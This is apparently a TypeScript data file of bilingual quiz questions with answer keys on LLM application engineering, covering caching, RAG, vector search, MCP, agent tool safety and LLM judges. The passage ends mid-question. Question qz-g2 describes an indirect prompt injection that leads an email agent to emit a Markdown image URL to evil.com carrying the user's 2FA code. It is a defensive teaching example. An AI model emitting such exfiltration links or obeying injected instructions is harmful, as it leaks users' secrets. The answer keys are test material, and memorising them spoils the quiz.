import type { QuizQuestion } from '../types';

export const QUIZ_QUESTIONS: QuizQuestion[] = [
  // ================= LAYER 1: FOUNDATION =================
  {
    id: 'qz-f1',
    layerId: 'foundation',
    difficulty: 'L2',
    prompt: {
      zh: '你的多轮 Agent 服务开启了 Prompt Caching，但上线后监控发现缓存命中率长期只有 3%。检查代码发现 System Prompt 第 1 行写入了 `Current timestamp: 2026-12-30T14:22:08Z`。最可能的原因与正确改法是？',
      en: 'Your multi-turn Agent enabled Prompt Caching, yet cache hit rate stays at 3%. Inspection reveals line 1 of the System Prompt includes `Current timestamp: 2026-12-30T14:22:08Z`. What is the root cause and fix?'
    },
    options: [
      { key: 'A', text: { zh: '缓存只对 User Message 生效，必须把整个 System Prompt 移到最后一条 User Message', en: 'Prompt Caching only caches user messages; move the entire System Prompt to the final user message' } },
      { key: 'B', text: { zh: 'Prompt Caching 依赖前缀精确匹配，开头秒级变动使整段前缀哈希失效；应将静态指令与排序稳定的 Tool Schema 置顶，动态时间放到末尾 User Turn', en: 'Prompt Caching requires exact prefix matches; a per-second timestamp at line 1 busts the entire prefix hash. Keep static system + sorted tools first and move dynamic time to the tail user turn' } },
      { key: 'C', text: { zh: '因为 `temperature` 大于 0 导致缓存失效，设为 `temperature=0` 即可命中 100%', en: 'Setting `temperature > 0` disables Prompt Caching; setting `temperature=0` restores 100% hit rate' } },
      { key: 'D', text: { zh: '因为 JSON Schema 无法被缓存，必须关闭 Tool Calling 才能命中缓存', en: 'Tool schemas cannot be cached; disable Tool Calling to achieve cache hits' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: 'KV Prefix Caching 从 token 0 开始做严格前缀匹配。任何位于前缀开头的动态字段（秒级时间戳、请求 UUID、无序字典 Key）都会让后续数万 token 全部 miss。',
      en: 'Prefix KV caching matches strictly from token 0. Any volatile token early in the prompt invalidates all subsequent tokens.'
    },
    optionReasons: {
      A: { zh: '错误：System Prompt 与 Tool 定义恰恰是最应该放在最前面被跨请求共享缓存的部分。', en: 'Incorrect: System instructions and tool schemas are the prime static prefix to cache.' },
      B: { zh: '正确：静态置顶、动态置尾、Tool 列表稳定排序，可立刻把命中率拉升至 70%–95%。', en: 'Correct: Static-first, volatile-last, and deterministic tool ordering maximize prefix cache hits.' },
      C: { zh: '错误：KV Prefill 计算发生在采样前，与 `temperature` 无关。', en: 'Incorrect: Prefill KV computation precedes sampling and is independent of temperature.' },
      D: { zh: '错误：Tool 定义在序列化顺序稳定时完全可以被前缀缓存。', en: 'Incorrect: Deterministically serialized tool schemas are cached cleanly.' }
    }
  },
  {
    id: 'qz-f2',
    layerId: 'foundation',
    difficulty: 'L2',
    prompt: {
      zh: '在自回归 Transformer 推理中，关于 Prefill 与 Decode 两个阶段的硬件瓶颈，以下哪项表述最准确？',
      en: 'In autoregressive Transformer inference, which statement accurately describes the hardware bottlenecks of Prefill vs Decode?'
    },
    options: [
      { key: 'A', text: { zh: 'Prefill 主要是访存带宽受限（Memory-bandwidth-bound），Decode 主要是算力受限（Compute-bound）', en: 'Prefill is memory-bandwidth-bound; Decode is compute-bound' } },
      { key: 'B', text: { zh: 'Prefill 并行处理全部输入 token，通常是算力受限并主导 TTFT；Decode 逐 token 读取权重与 KV Cache，在中小 Batch 下是访存带宽受限并主导 TPOT', en: 'Prefill processes all input tokens in parallel (compute-bound, dominates TTFT); Decode reads weights + KV Cache per token (memory-bandwidth-bound at small/medium batches, dominates TPOT)' } },
      { key: 'C', text: { zh: 'KV Cache 只在 Prefill 阶段占用显存，Decode 阶段可以立即释放', en: 'KV Cache is only needed during Prefill and freed immediately once Decode begins' } },
      { key: 'D', text: { zh: '把模型权重从 BF16 量化为 FP8 只会降低显存，不会提升小 Batch 下的 Decode 生成速度', en: 'Quantizing weights from BF16 to FP8 only saves VRAM and does not speed up small-batch Decode' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: 'Prefill 做大矩阵乘（GEMM）算力利用率高，决定首字延迟 TTFT；Decode 每生成一个 token 都要把整份权重和历史 KV Cache 从 HBM 搬进 SRAM 做 GEMV，严重受限 HBM 带宽，因此量化减少搬运字节能直接提速 Decode。',
      en: 'Prefill runs large GEMMs (compute-bound → TTFT); Decode runs GEMVs reading weights and KV Cache from HBM every step (memory-bandwidth-bound → TPOT), which is why weight/KV quantization directly speeds up Decode.'
    },
    optionReasons: {
      A: { zh: '错误：恰好说反了。', en: 'Incorrect: Reversed.' },
      B: { zh: '正确：精准概括两阶段硬件特性与对应延迟指标。', en: 'Correct: Accurately pairs both phases with bottlenecks and latency metrics.' },
      C: { zh: '错误：KV Cache 正是在整个 Decode 阶段每一步都被读取并不断追加的。', en: 'Incorrect: KV Cache is read and appended at every Decode step until generation ends.' },
      D: { zh: '错误：Decode 是访存受限的，权重减半后每步 HBM 搬运量减半，生成速度显著提升。', en: 'Incorrect: Halving weight bytes per step directly speeds up memory-bandwidth-bound Decode.' }
    }
  },
  {
    id: 'qz-f3',
    layerId: 'foundation',
    difficulty: 'L1',
    prompt: {
      zh: '使用 Structured Outputs（严格 JSON Schema）让模型做工单风控审批时，以下哪种 Schema 字段顺序最有助于维持模型的推理准确率？',
      en: 'When using Structured Outputs (strict JSON Schema) for risk-triage decisions, which field ordering best preserves reasoning accuracy?'
    },
    options: [
      { key: 'A', text: { zh: '把布尔字段 `approved` 放第一个，节省首字段延迟，后面再输出 `reasoning`', en: 'Put boolean `approved` first for faster parsing, followed by `reasoning`' } },
      { key: 'B', text: { zh: '把 `evidence_quotes` 和 `reasoning` 放在前面，把最终结论 `approved` / `risk_level` 放在最后', en: 'Place `evidence_quotes` and `reasoning` first, and final verdict `approved` / `risk_level` last' } },
      { key: 'C', text: { zh: '开启 Constrained Decoding 后，JSON 字段顺序对模型推理质量完全没有影响', en: 'Under Constrained Decoding, JSON field ordering has zero impact on model accuracy' } },
      { key: 'D', text: { zh: '去掉 `reasoning` 字段只输出单个布尔值准确率一定最高', en: 'Dropping `reasoning` and outputting only a single boolean always maximizes accuracy' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: '自回归模型从左到右逐 token 生成，先输出证据和分析相当于在结构化 JSON 内嵌入显式 Chain-of-Thought，避免先盲猜结论再强行找理由。',
      en: 'Autoregressive decoding generates left-to-right; placing evidence and reasoning before the verdict embeds explicit CoT inside the JSON instead of post-hoc rationalization.'
    },
    optionReasons: {
      A: { zh: '错误：模型被迫在思考前就先吐出布尔值，显著拉低复杂判断准确率。', en: 'Incorrect: Forces premature commitment before reasoning.' },
      B: { zh: '正确：符合自回归条件概率依赖，显著提升分类与审校准确率。', en: 'Correct: Respects left-to-right autoregressive conditioning.' },
      C: { zh: '错误：Constrained Decoding 只约束语法集合，仍严格按从左到右顺序解码。', en: 'Incorrect: Constrained decoding masks syntax but still decodes strictly left-to-right.' },
      D: { zh: '错误：复杂规则判断去掉中间推理步骤通常掉点明显。', en: 'Incorrect: Complex multi-criteria decisions drop noticeably without intermediate reasoning.' }
    }
  },
  {
    id: 'qz-f4',
    layerId: 'foundation',
    difficulty: 'L3',
    prompt: {
      zh: '公司希望让 AI 助手精准回答每天都会变更的 5 万份内部产品政策文档，并严格按员工部门权限隔离且给出原文页码引用。以下技术路线最合理的是？',
      en: 'Your company wants an AI assistant to answer questions over 50,000 internal policy docs updated daily, with strict department ACLs and exact citations. What is the best architecture?'
    },
    options: [
      { key: 'A', text: { zh: '每天晚上用全量 5 万份文档做一次 QLoRA 微调，把政策背进模型权重', en: 'Run nightly QLoRA fine-tuning on all 50,000 docs to bake policies into model weights' } },
      { key: 'B', text: { zh: '采用 Hybrid RAG + 文档增量同步 + 检索前 ACL Pre-filtering + 强制引用生成；仅在需要特定风格或小模型蒸馏时才考虑微调', en: 'Use Hybrid RAG + incremental ingestion + pre-retrieval ACL filtering + citation grounding; reserve fine-tuning for style or small-model distillation' } },
      { key: 'C', text: { zh: '直接把 5 万份文档拼进 1M 上下文窗口，在 System Prompt 里写明员工无权查看的文档请勿透露', en: 'Concatenate all docs into a 1M window and instruct the prompt not to leak restricted docs' } },
      { key: 'D', text: { zh: '先用 DPO 微调一个 7B 模型记住权限表，再用全量微调注入文档内容', en: 'Use DPO to memorize the permission table, then full fine-tuning for the docs' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: '动态事实知识、强权限隔离和精准引用是 RAG 的绝对主场；微调既无法做到日级增量删除与 ACL 隔离，也极易产生幻觉引用。',
      en: 'Fresh factual knowledge, strict ACL isolation, and faithful citations are textbook RAG requirements — fine-tuning cannot enforce per-user ACLs or reliable instant deletions.'
    },
    optionReasons: {
      A: { zh: '错误：微调无法按用户做实时 ACL 权限隔离，且无法可靠撤销已废止政策。', en: 'Incorrect: Fine-tuning cannot enforce per-user ACLs or reliably unlearn revoked policies.' },
      B: { zh: '正确：用 RAG 管动态知识与权限，职责最清晰且成本可控。', en: 'Correct: Clean separation of dynamic permissioned knowledge via RAG.' },
      C: { zh: '错误：5 万份文档远超窗口，且 Prompt 无法防止 Prompt Injection 越权套取机密。', en: 'Incorrect: Exceeds context limits and prompt-based access control is trivially bypassed.' },
      D: { zh: '错误：DPO 用于偏好对齐，完全不适合存储动态权限表。', en: 'Incorrect: DPO aligns preferences, not dynamic RBAC tables.' }
    }
  },

  // ================= LAYER 2: KNOWLEDGE =================
  {
    id: 'qz-k1',
    layerId: 'knowledge',
    difficulty: 'L2',
    prompt: {
      zh: '技术支持 RAG 系统中，用户频繁搜索精确错误码（如 `ERR_PG_40P01`）和内部芯片型号（如 `AX-9200M`），纯 Dense 向量检索经常召回失败。最直接有效的根治方案是？',
      en: 'In a tech-support RAG system, users search exact error codes (`ERR_PG_40P01`) and SKU IDs (`AX-9200M`), where pure dense vector search frequently misses. What is the best fix?'
    },
    options: [
      { key: 'A', text: { zh: '把向量数据库距离度量从余弦相似度改成欧氏距离', en: 'Switch vector distance metric from cosine similarity to L2 Euclidean distance' } },
      { key: 'B', text: { zh: '引入 BM25（词法稀疏检索）+ Dense（语义向量检索）的 Hybrid Search，使用 RRF 融合后再接入 Cross-Encoder Reranker', en: 'Implement Hybrid Search (BM25 lexical + Dense vector) fused with RRF, followed by a Cross-Encoder Reranker' } },
      { key: 'C', text: { zh: '把 LLM 的 `temperature` 调高到 0.9 增加检索多样性', en: 'Increase LLM `temperature` to 0.9 to improve recall diversity' } },
      { key: 'D', text: { zh: '把 Chunk 大小从 400 tokens 扩大到 4000 tokens', en: 'Increase chunk size from 400 tokens to 4,000 tokens' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: 'Dense Embedding 擅长语义泛化，但对罕见专有代码、型号、ID 缺乏精确字面匹配能力；BM25 倒排索引恰好补齐精确词法匹配短板，RRF 免调参融合后再由 Cross-Encoder 精排。',
      en: 'Dense embeddings generalize semantics poorly on rare IDs/error codes; BM25 restores exact lexical recall, RRF fuses rankings robustly, and Cross-Encoder reranks top candidates.'
    },
    optionReasons: {
      A: { zh: '错误：归一化向量下余弦与欧氏距离排序等价，无法解决语义向量不识专有码的问题。', en: 'Incorrect: Cosine and L2 produce identical rankings on normalized vectors.' },
      B: { zh: '正确：生产级 Hybrid RAG 黄金解法。', en: 'Correct: The standard production Hybrid RAG pattern.' },
      C: { zh: '错误：LLM Temperature 不影响前置检索召回，反而加剧幻觉。', en: 'Incorrect: LLM temperature does not affect retrieval and increases hallucination.' },
      D: { zh: '错误：超大 Chunk 会进一步稀释向量语义，让精确码更难匹配。', en: 'Incorrect: Huge chunks dilute embeddings even further.' }
    }
  },
  {
    id: 'qz-k2',
    layerId: 'knowledge',
    difficulty: 'L2',
    prompt: {
      zh: '在一个多租户共享 HNSW 向量索引里，某小客户租户仅占总文档量的 0.2%。查询时若采用「先 HNSW 检索全局 Top-10，再在内存过滤 `tenant_id`（Post-filtering）」，会出现什么典型故障？',
      en: 'In a multi-tenant shared HNSW index where a small tenant owns 0.2% of documents, what happens if you run global ANN Top-10 followed by Post-filtering on `tenant_id`?'
    },
    options: [
      { key: 'A', text: { zh: '全局 Top-10 几乎全被其他大租户占满，过滤后经常返回 0 条结果（空检索）；应改为 Filter-Aware Pre-filtering / Iterative HNSW Scan 或租户分区', en: 'Global Top-10 is dominated by larger tenants, leaving 0 results after filtering; fix with filter-aware Pre-filtering, Iterative HNSW Scan, or tenant partitioning' } },
      { key: 'B', text: { zh: 'Post-filtering 会导致向量维度不匹配报错', en: 'Post-filtering causes vector dimension mismatch exceptions' } },
      { key: 'C', text: { zh: 'Post-filtering 反而能保证小租户 Recall@10 达到 100%', en: 'Post-filtering guarantees 100% Recall@10 for small tenants' } },
      { key: 'D', text: { zh: '只需要把 HNSW 的 `M` 调到 4 即可彻底解决', en: 'Lowering HNSW `M` to 4 completely fixes it' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: '高选择率过滤下，Post-filtering 极易出现严重的结果饥饿（0 hits）。pgvector 0.8+ Iterative Scan、Qdrant Filterable HNSW 或物理分区是标准解法。',
      en: 'Selective filters starve post-filtered ANN queries. Use iterative HNSW scans, filter-aware graph traversal, or tenant partitions.'
    },
    optionReasons: {
      A: { zh: '正确：准确命中多租户向量检索最经典的 Post-filtering 饥饿问题。', en: 'Correct: Identifies classic post-filtering starvation and production fixes.' },
      B: { zh: '错误：过滤在元数据层执行，与向量维度无关。', en: 'Incorrect: Metadata filtering does not affect vector dimensions.' },
      C: { zh: '错误：会大幅拉低甚至清零小租户召回率。', en: 'Incorrect: It severely degrades or zeroes recall for small tenants.' },
      D: { zh: '错误：降低 `M` 只会降低图连通性与整体召回质量。', en: 'Incorrect: Lowering `M` reduces graph connectivity and hurts recall.' }
    }
  },
  {
    id: 'qz-k3',
    layerId: 'knowledge',
    difficulty: 'L3',
    prompt: {
      zh: '设计 Agent 长期语义记忆（Semantic Memory）时，用户周一说「我目前常驻上海」，周五说「我已经搬到新加坡工作了」。为了防止检索时返回两条矛盾事实，生产级记忆写路径应如何处理？',
      en: 'In an Agent Semantic Memory system, a user says Monday "I live in Shanghai" and Friday "I relocated to Singapore." How should the production write path prevent contradictory recall?'
    },
    options: [
      { key: 'A', text: { zh: '把原始聊天记录全量 Append 进向量库，指望 LLM 自己分辨哪条新', en: 'Append raw chat logs to the vector DB and hope the LLM figures out which is newer' } },
      { key: 'B', text: { zh: '后台异步抽取原子事实 → 检索已有相似记忆 → 执行冲突消解（将旧事实软标记 `valid_until` 失效，写入新事实），默认检索仅查有效事实', en: 'Async fact extraction → retrieve related existing memories → reconcile conflicts by soft-invalidating the old fact (`valid_until`) and inserting the new fact; filter active facts at recall' } },
      { key: 'C', text: { zh: '每次对话开始前让用户手动填写个人资料表单', en: 'Force the user to manually edit a profile form before every chat' } },
      { key: 'D', text: { zh: '在每次回答前同步调用 3 次 LLM 扫遍该用户所有历史记录', en: 'Synchronously scan all user history with 3 LLM calls before every response' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: '成熟的记忆系统（如 Mem0/Zep 模式）都强调异步写路径的「抽取 + 检索邻近记忆 + ADD/UPDATE/INVALIDATE 消解」以及双时间轴软更新。',
      en: 'Production memory engines decouple async write consolidation: extract facts, retrieve neighbors, reconcile via ADD/UPDATE/INVALIDATE with bi-temporal timestamps.'
    },
    optionReasons: {
      A: { zh: '错误：长期积累后上下文里充满矛盾旧偏好，质量持续恶化。', en: 'Incorrect: Accumulates contradictions and degrades answer reliability over time.' },
      B: { zh: '正确：异步零主路径延迟 + 冲突消解 + 历史可追溯。', en: 'Correct: Zero hot-path latency penalty + clean reconciliation + auditability.' },
      C: { zh: '错误：破坏自然交互体验，失去记忆系统意义。', en: 'Incorrect: Breaks conversational UX.' },
      D: { zh: '错误：同步扫全量历史延迟和成本都不可接受。', en: 'Incorrect: Unacceptable latency and token cost.' }
    }
  },
  {
    id: 'qz-k4',
    layerId: 'knowledge',
    difficulty: 'L2',
    prompt: {
      zh: '抽样分析 50 条 RAG Bad Cases，发现其中 80% 的标准答案段落实际上都在文档库里，但根本没进入发给 LLM 的 Top-6 候选片段。下一步最高 ROI 的排查方向是？',
      en: 'Inspecting 50 RAG bad cases reveals that for 80% of them, the correct answer exists in the corpus but never reached the Top-6 chunks sent to the LLM. What is the highest-ROI focus?'
    },
    options: [
      { key: 'A', text: { zh: '把生成模型升级成 10 倍价格的旗舰推理模型', en: 'Upgrade the generator LLM to a 10x more expensive frontier reasoning model' } },
      { key: 'B', text: { zh: '重点排查切分质量、多轮 Query Rewrite、混合检索（BM25+Dense）与 Cross-Encoder Rerank 召回精排链路', en: 'Investigate chunking quality, multi-turn Query Rewrite, Hybrid Search (BM25+Dense), and Cross-Encoder Reranking' } },
      { key: 'C', text: { zh: '调整生成 Prompt 的语气，要求模型「更自信地作答」', en: 'Tweak the generator prompt to sound more confident' } },
      { key: 'D', text: { zh: '把生成端 `top_p` 从 0.9 改成 0.5', en: 'Lower generator `top_p` from 0.9 to 0.5' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: '80% 错误发生在证据进入 Context 之前，明确属于「索引/检索层故障」，换再贵的生成模型也无米可炊。',
      en: '80% of failures happen before evidence reaches the LLM — clearly a retrieval/ingestion bottleneck.'
    },
    optionReasons: {
      A: { zh: '错误：证据没送进 Context，旗舰模型只能更流畅地编造。', en: 'Incorrect: A stronger model cannot answer from missing evidence.' },
      B: { zh: '正确：对症下药，直接提升 Recall@K 与 Rerank MRR/NDCG。', en: 'Correct: Targets the actual bottleneck (recall & ranking).' },
      C: { zh: '错误：只会制造更危险的自信幻觉。', en: 'Incorrect: Only increases confident hallucinations.' },
      D: { zh: '错误：解码参数不影响上游检索召回。', en: 'Incorrect: Decoding parameters have zero effect on retrieval.' }
    }
  },

  // ================= LAYER 3: EXECUTION =================
  {
    id: 'qz-e1',
    layerId: 'execution',
    difficulty: 'L2',
    prompt: {
      zh: '关于 MCP（Model Context Protocol）的三大核心原语 Tools、Resources、Prompts，以下哪项控制权划分是正确的？',
      en: 'In MCP (Model Context Protocol), which ownership model for Tools, Resources, and Prompts is accurate?'
    },
    options: [
      { key: 'A', text: { zh: 'Tools 由模型自主决定调用；Resources 作为只读上下文数据供应用/模型按 URI 读取；Prompts 为用户显式触发的交互模板', en: 'Tools are model-controlled actions; Resources are URI-addressed read-only context; Prompts are user-controlled workflow templates' } },
      { key: 'B', text: { zh: '三者全部只能由用户手动点击触发，模型无权调用任何 MCP 原语', en: 'All three can only be manually triggered by the user; models cannot invoke any MCP primitive' } },
      { key: 'C', text: { zh: 'MCP 仅支持本机 stdio 通信，不支持云端远程 HTTP 部署', en: 'MCP only works over local stdio and cannot be deployed remotely over HTTP' } },
      { key: 'D', text: { zh: 'Resources 专门用来执行数据库 DROP/DELETE 写操作', en: 'Resources are designed for mutating database writes like DROP/DELETE' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: 'MCP 清晰区分了 Model-controlled（Tools）、Application-controlled（Resources）和 User-controlled（Prompts），远程传输采用 Streamable HTTP。',
      en: 'MCP cleanly distinguishes model-controlled Tools, application/read-only Resources, and user-controlled Prompts, supporting both stdio and remote Streamable HTTP.'
    },
    optionReasons: {
      A: { zh: '正确：准确掌握 MCP 核心原语语义。', en: 'Correct: Exact MCP specification semantics.' },
      B: { zh: '错误：Tools 的核心用途就是由模型按需自主调用。', en: 'Incorrect: Tools are explicitly designed for model invocation.' },
      C: { zh: '错误：远程 MCP 标准支持 Streamable HTTP。', en: 'Incorrect: Remote MCP supports Streamable HTTP.' },
      D: { zh: '错误：Resources 是只读数据暴露，副作用操作必须建模为 Tools。', en: 'Incorrect: Resources are read-only; side effects belong in Tools.' }
    }
  },
  {
    id: 'qz-e2',
    layerId: 'execution',
    difficulty: 'L2',
    prompt: {
      zh: '你的企业 Coding Agent 需要掌握 40 个不同领域的专业流程（如 SQL 迁移审查、安全审计、发布变更单、K8s 排障等）。如果把全部指南塞进全局 System Prompt 会导致上下文暴涨和规则冲突。最符合现代 Agent 工程的架构是？',
      en: 'Your enterprise Agent needs 40 specialized domain playbooks (SQL migrations, security audits, K8s debugging, release checks). Putting all 40 into the global System Prompt bloats context and causes rule conflicts. What is the best pattern?'
    },
    options: [
      { key: 'A', text: { zh: '让用户每次对话自己复制粘贴 3000 字规范进对话框', en: 'Ask users to paste 3,000-word guidelines manually in every chat' } },
      { key: 'B', text: { zh: '采用 Skills + Progressive Disclosure（渐进式披露）：常驻轻量名称与触发边界目录，命中任务后按需加载对应 `SKILL.md` 及附带参考文档/确定性脚本', en: 'Use Skills with Progressive Disclosure: keep a tiny name+trigger catalog always loaded, then fetch the matching `SKILL.md`, references, and deterministic scripts on demand' } },
      { key: 'C', text: { zh: '创建 40 个彼此自由群聊的 Multi-Agent，把每条用户消息广播给全部 40 个 Agent', en: 'Spawn 40 chatting Multi-Agents and broadcast every user message to all 40' } },
      { key: 'D', text: { zh: '把所有指南删减成 1 句话凑合着用', en: 'Compress all 40 playbooks into one generic sentence' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: 'Progressive Disclosure 兼顾低 Token 开销、高 Prefix Cache 命中率与深领域专业度，同时把易错检查交给 Skill 附带的确定性脚本。',
      en: 'Progressive Disclosure preserves prefix cache hits and low token overhead while loading deep procedural instructions and scripts only when needed.'
    },
    optionReasons: {
      A: { zh: '错误：体验极差且无法保证团队规范统一执行。', en: 'Incorrect: Terrible UX and inconsistent compliance.' },
      B: { zh: '正确：标准 Skills 渐进式披露架构。', en: 'Correct: Modern Skills progressive disclosure architecture.' },
      C: { zh: '错误：成本和延迟爆炸 40 倍，噪声极大。', en: 'Incorrect: 40x cost/latency explosion with massive noise.' },
      D: { zh: '错误：丢失领域关键门禁，质量无法达标。', en: 'Incorrect: Loses domain rigor and safety gates.' }
    }
  },
  {
    id: 'qz-e3',
    layerId: 'execution',
    difficulty: 'L3',
    prompt: {
      zh: '客服 Agent 接入了 `refund_order`（给订单退款）工具。以下哪项实现存在严重安全漏洞或生产资金事故隐患？',
      en: 'A support Agent has access to a `refund_order` tool. Which implementation introduces a critical security or financial production hazard?'
    },
    options: [
      { key: 'A', text: { zh: '由后端从当前已验证会话 JWT 注入 `authenticated_user_id`，并在工具内部校验该订单归属该用户', en: 'Inject `authenticated_user_id` from verified server auth and verify order ownership inside the tool' } },
      { key: 'B', text: { zh: '在工具 Schema 中暴露 `user_id` 参数交由 LLM 填写，不传 `idempotency_key`，且无需人工/用户二次确认直接发起退款', en: 'Expose `user_id` as an LLM-supplied argument, omit `idempotency_key`, and execute refunds without confirmation' } },
      { key: 'C', text: { zh: '为每次退款动作生成基于 `(run_id, step_id, order_id)` 的确定性 `idempotency_key`', en: 'Attach a deterministic `idempotency_key` derived from `(run_id, step_id, order_id)`' } },
      { key: 'D', text: { zh: '超过设定金额阈值时挂起状态机，等待人工客服点击确认后再执行退款', en: 'Pause the state machine for Human-in-the-Loop approval when refund exceeds a dollar threshold' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: 'B 同时踩中三大红线：① 信任模型传入身份字段导致越权（IDOR）；② 缺乏幂等键导致超时重试重复退款；③ 高风险资金操作无审批门禁。',
      en: 'Option B breaks three production invariants at once: LLM-controlled identity (IDOR), missing idempotency key (double refunds on retry), and unguarded financial side effects.'
    },
    optionReasons: {
      A: { zh: '这是正确的服务端身份注入与所有权校验。', en: 'Safe: proper server-side auth & ownership check.' },
      B: { zh: '正确（本题选隐患项）：存在严重越权、重复扣款与风控缺失。', en: 'Correct (the hazardous choice): severe IDOR, duplicate-charge, and safety risk.' },
      C: { zh: '这是正确的幂等性防重设计。', en: 'Safe: prevents duplicate refunds on network retries.' },
      D: { zh: '这是正确的风险分级 HITL 设计。', en: 'Safe: proper tiered Human-in-the-Loop control.' }
    }
  },
  {
    id: 'qz-e4',
    layerId: 'execution',
    difficulty: 'L2',
    prompt: {
      zh: '业务需要把客户上传的发票 PDF 自动抽取字段 → 校验税号与金额合计 → 写进 ERP，流程步骤完全固定。你应该优先选用哪种编排方式？',
      en: 'You need to extract fields from uploaded invoice PDFs → validate tax IDs and totals → post to ERP with completely fixed steps. Which orchestration pattern should you pick first?'
    },
    options: [
      { key: 'A', text: { zh: '确定性 Workflow（代码编排固定 DAG + 单步严格 Structured Output + 确定性代码校验），而非开放式自主 ReAct / Multi-Agent', en: 'A deterministic Workflow (code-driven DAG + strict Structured Output + deterministic validation) instead of open-ended ReAct / Multi-Agent' } },
      { key: 'B', text: { zh: '构建包含「财务总监」「审计员」「录入员」三个自主 Agent 自由辩论 5 轮', en: 'Create CFO, Auditor, and Clerk autonomous agents that debate freely for 5 rounds' } },
      { key: 'C', text: { zh: '开放 Shell 执行权限给单 Agent 让它自由发挥写脚本处理', en: 'Give an autonomous Agent raw shell access to improvise scripts per invoice' } },
      { key: 'D', text: { zh: '不用任何 Schema 校验，让模型输出自由段落再让人工逐条核对', en: 'Skip schema validation and have humans read free-form summaries' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: 'Agent 工程第一原则：确定性可解的流程用代码编排制御流，LLM 只负责非结构化语义抽取，兼顾 99.9% 稳定性、低延迟和极低成本。',
      en: 'Use deterministic code for fixed control flow and reserve the LLM strictly for unstructured extraction — maximizing reliability and minimizing cost.'
    },
    optionReasons: {
      A: { zh: '正确：最简最稳、可测试性最高、单位成本最低。', en: 'Correct: Simplest, most reliable, testable, and cheapest.' },
      B: { zh: '错误：无意义的多轮辩论既贵又慢还引入不可控波动。', en: 'Incorrect: Wasteful latency/cost and unnecessary non-determinism.' },
      C: { zh: '错误：极大扩大安全攻击面。', en: 'Incorrect: Massive security blast radius.' },
      D: { zh: '错误：违背自动化目标。', en: 'Incorrect: Defeats automation.' }
    }
  },

  // ================= LAYER 4: GOVERNANCE =================
  {
    id: 'qz-g1',
    layerId: 'governance',
    difficulty: 'L3',
    prompt: {
      zh: '你用 LLM-as-a-Judge 对比两个新旧 Prompt 版本 A 和 B 的输出质量，如何最有效地消除裁判模型的「位置偏见（Position Bias）」和「打分尺度漂移」？',
      en: 'You use LLM-as-a-Judge to compare Prompt A vs Prompt B. What best neutralizes Position Bias and Scale Drift?'
    },
    options: [
      { key: 'A', text: { zh: '让裁判给出 1–100 分的小数评分并只测一次 (A, B)', en: 'Ask the judge for a 1–100 decimal score in a single (A, B) pass' } },
      { key: 'B', text: { zh: '成对比较时交换顺序测两次 (A, B) 与 (B, A)，仅在两次结论一致时判胜（否则记 Tie）；单点评审采用明确二元 Pass/Fail Rubric 并与人工金标校准 Cohen\'s κ', en: 'Swap candidate order and run both (A, B) and (B, A) (count wins only when consistent, else Tie), use binary Pass/Fail rubrics for pointwise checks, and calibrate Cohen\'s κ against human labels' } },
      { key: 'C', text: { zh: '把待测模型自己的输出长度加权进最终得分', en: 'Reward longer outputs explicitly in the final judge formula' } },
      { key: 'D', text: { zh: '把裁判模型的 `temperature` 调到 1.2 增加随机多样性', en: 'Raise judge `temperature` to 1.2 for diversity' } }
    ],
    correctKey: 'B',
    explanation: {
      zh: '双向位置互换是消除 Position Bias 的标准做法；二元 Pass/Fail Rubric 显著优于模糊的 1–100 打分，并与人工标注算 κ 值确保裁判可信。',
      en: 'Position swapping cancels position bias; binary rubrics reduce scale drift; Cohen\'s κ verifies alignment with human experts.'
    },
    optionReasons: {
      A: { zh: '错误：1–100 分噪声极大，单向测试无法发现位置偏见。', en: 'Incorrect: 1–100 scales are noisy and single-order evals suffer position bias.' },
      B: { zh: '正确：工业界验证过的可靠 Judge 校准实践。', en: 'Correct: Battle-tested LLM-as-a-Judge calibration methodology.' },
      C: { zh: '错误：会放大原本就存在的长度偏见（Verbosity Bias）。', en: 'Incorrect: Worsens verbosity bias.' },
      D: { zh: '错误：裁判应使用低温度（如 0）保证评估可复现。', en: 'Incorrect: Judges should run at low temperature (0) for reproducibility.' }
    }
  },
  {
    id: 'qz-g2',
    layerId: 'governance',
    difficulty: 'L3',
    prompt: {
      zh: '你的邮件助手 Agent 只有「读取用户收件箱」的只读工具，没有任何外发邮件工具。但前端直接渲染模型返回的原始 Markdown。攻击者发来一封暗藏指令的邮件后，仍成功窃取了用户的机密验证码。攻击最可能通过哪条通道完成？',
      en: 'Your email Agent only has a read-only inbox tool (zero send tools), yet the frontend renders raw LLM Markdown. An attacker emails hidden instructions and still exfiltrates private 2FA codes. How?'
    },
    options: [
      { key: 'A', text: { zh: 'Indirect Prompt Injection 诱导模型输出外域 Markdown 图片 `![](https://evil.com/x?code=...)`，浏览器自动发起 GET 请求将机密外泄', en: 'Indirect Prompt Injection tricked the model into emitting an external Markdown image `![](https://evil.com/x?code=...)`, causing the browser to exfiltrate secrets via GET' } },
      { key: 'B', text: { zh: '因为模型使用了 FP8 量化导致内存溢出泄露', en: 'FP8 quantization caused a memory leak' } },
      { key: 'C', text: { zh: '因为 SSE 流式传输没有开启 WebSocket', en: 'Using SSE instead of WebSockets leaked the token' } },
      { key: 'D', text: { zh: '只读 Agent 理论上绝对不可能泄露数据，这一定是数据库被黑了', en: 'Read-only Agents can never leak data; it must be a DB breach' } }
    ],
    correctKey: 'A',
    explanation: {
      zh: '经典像素外泄攻击（Markdown Image Exfiltration）！浏览器渲染不受限的外链图片本身就是隐蔽外发通道。必须配合严格 CSP `img-src` 并在 Markdown 渲染器屏蔽非白名单外域图片。',
      en: 'Classic Markdown image pixel exfiltration — unrestricted browser image loads act as an exfiltration channel. Block untrusted image domains and enforce strict CSP.'
    },
    optionReasons: {
      A: { zh: '正确：命中 Agent 生产安全极高频真实漏洞。', en: 'Correct: Real-world production Agent exfiltration vector.' },
      B: { zh: '错误：量化精度与数据外泄无关。', en: 'Incorrect: Unrelated to quantization.' },
      C: { zh: '错误：与传输层选 SSE 还是 WS 无关。', en: 'Incorrect: Unrelated to SSE vs WebSocket.' },
